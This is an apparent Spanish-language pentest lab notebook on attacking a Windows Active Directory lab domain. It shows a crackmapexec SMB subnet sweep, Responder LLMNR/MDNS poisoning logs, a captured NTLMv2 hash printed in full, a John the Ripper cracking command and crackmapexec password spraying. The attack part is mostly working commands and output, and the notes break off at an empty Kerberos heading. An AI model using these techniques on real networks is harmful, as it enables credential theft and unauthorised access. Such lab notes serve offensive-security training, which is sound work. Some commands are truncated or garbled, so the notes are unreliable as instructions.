Con la herramienta crackmapexec podemos escanear una red por protocolo:
### ```crackmapexec smb 192.168.19.0/24:```

┌──(root㉿kali)-[/home/kali]
└─# crackmapexec smb 192.168.19.0/24                                         
SMB         192.168.19.1    445    BK               [*] Windows 11 / Server 2025 Build 26100 x64 (name:BK) (domain:bk) (signing:True) (SMBv1:False)
SMB         192.168.19.136  445    CLIENTE1         [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENTE1) (domain:emacorp.local) (signing:False) (SMBv1:False)
SMB         192.168.19.135  445    PC-BK            [*] Windows 10 / Server 2019 Build 19041 x64 (name:PC-BK) (domain:emacorp.local) (signing:False) (SMBv1:False)
SMB         192.168.19.134  445    DC-EMACORP       [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC-EMACORP) (domain:emacorp.local) (signing:True) (SMBv1:False)

Con esto estamos enumerando la red del DNS.
La firma del bloque de mensajes del servidor (SMB) es una característica de seguridad que usa la clave de sesión y el conjunto de cifrado para agregar una firma a un mensaje que va a través de una conexión.
(SMBv1:False)
Comenzamos a envenenar el trafico:
primero escuchamos el trafico con:

### responder -I eth0

+] Listening for events...                                                  

[*] [MDNS] Poisoned answer sent to 192.168.19.134  for name DC-EMACORP.local
[*] [LLMNR]  Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP                                                                        
[*] [MDNS] Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP.local                                                                    
[*] [LLMNR]  Poisoned answer sent to 192.168.19.134 for name DC-EMACORP
[*] [MDNS] Poisoned answer sent to 192.168.19.134  for name DC-EMACORP.local
[*] [LLMNR]  Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP                                                                        
[*] [MDNS] Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP.local                                                                    
[*] [LLMNR]  Poisoned answer sent to 192.168.19.134 for name DC-EMACORP

SMB] NTLMv2-SSP Client   : fe80::9beb:cae0:3785:b8c8
[SMB] NTLMv2-SSP Username : EMACORP\bk
[SMB] NTLMv2-SSP Hash     : bk::EMACORP:2c865e49ba3d58ea:A90EFE7F29A8D0694448502DD4E003D7:0101000000000000003407E75342DC0107DFAC85BF9F01AF0000000002000800                                                                                                                                                                             53004C004A00460001001E00570049004E002D004F00590037004200310043005400540050004                                                                                                                                                                             600530004003400570049004E002D004F0059003700420031004300540054005000460053002E                                                                                                                                                                             0053004C004A0046002E004C004F00430041004C000300140053004C004A0046002E004C004F0                                                                                                                                                                             0430041004C000500140053004C004A0046002E004C004F00430041004C0007000800003407E7                                                                                                                                                                             5342DC0106000400020000000800300030000000000000000000000000200000D0DC1AB920B35                                                                                                                                                                             D5C2C20B58BB30E69E1F1E353D0F43EC316362957B28DC19BBC0A001000000000000000000000                                                                                                                                                                             000000000000000900220063006900660073002F0065006D00610063006F0072002E006C006F0                                                                                                                                                                             0630061006C000000000000000000 

HASH NTLM vs NTLMV2
NTLMV2 es mas largo: y hay que usar fuerza bruta.
NTLM se puede usar como autenticación.

john -w=con  hash3.txt
 -w= wordlist file
intentamos loguearnos con las contraseñas:
crackmapexec smb 192.168.19.0/24 -u 'bk' -p 'password'
##############################################################################################################33
Kerberos 



